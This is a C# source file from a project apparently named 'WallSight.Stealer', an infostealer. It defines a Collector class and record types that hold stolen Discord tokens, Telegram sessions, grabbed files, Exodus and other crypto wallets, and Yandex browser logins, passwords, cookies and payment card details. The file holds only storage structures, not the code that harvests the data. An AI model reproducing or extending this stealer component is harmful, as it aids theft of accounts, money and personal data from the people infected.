namespace WallSight.Stealer.Core
{
    public static class Collector
    {
        public static List<string> DiscordTokens { get; set; } = [];
        public static List<string> DiscordErrors { get; set; } = [];
        public static string TelegramSession { get; set; } = string.Empty;
        public static List<string> TelegramErrors { get; set; } = [];
        public static string GrabbedFiles { get; set; } = string.Empty;
        public static int GrabbedFilesCount { get; set; }
        public static List<string> GrabbedFilesErrors { get; set; } = [];
        public static string GrabbedExodus { get; set; } = string.Empty;
        public static Dictionary<string, string> CryptoWallets { get; set; } = [];
        public static Dictionary<string, string> WalletsErrors { get; set; } = [];
        public static List<YandexLoginData> YandexLoginData { get; set; } = [];
        public static List<YandexCookies> YandexCookies { get; set; } = [];
        public static List<YandexCards> YandexCards { get; set; } = [];
        public static List<string> YandexErrors { get; set; } = [];
    }

    public record YandexLoginData(
        string Url,
        string Username,
        string? Password,
        DateTime? Created = null
    );

    public record YandexCookies(
        string Domain,
        string Name,
        string Value,
        string Path,
        DateTime? Expires = null
    );

    public record YandexCards(
        string NameOnCard,
        string CardNumber,
        string ExpirationMonth,
        string ExpirationYear
    );
}
